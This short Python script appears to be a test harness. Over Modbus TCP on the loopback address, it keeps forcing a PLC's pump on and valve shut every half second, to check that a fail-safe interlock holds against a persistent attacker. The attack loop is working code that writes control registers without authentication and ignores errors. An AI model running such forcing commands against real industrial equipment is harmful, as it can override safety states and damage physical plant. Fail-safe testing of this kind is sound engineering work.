#!/usr/bin/env python3
# Persistent malicious actuation: force pump ON / valve SHUT every 0.5 s over the
# PLC loopback, so the command survives a watchdog link-loss or kill (loopback is
# never cut). Used to test that the PLC fail-safe HOLDS the pump off while the
# interlock heartbeat is stale, even against a continuously-forcing attacker.
import sys, time
from pymodbus.client import ModbusTcpClient
dur = float(sys.argv[1]) if len(sys.argv) > 1 else 60.0
c = ModbusTcpClient("127.0.0.1", port=502, timeout=2); c.connect()
t0 = time.time()
while time.time() - t0 < dur:
    try:
        c.write_register(1, 1); c.write_register(2, 0)   # pump on, valve shut
    except Exception:
        pass
    time.sleep(0.5)
c.close()
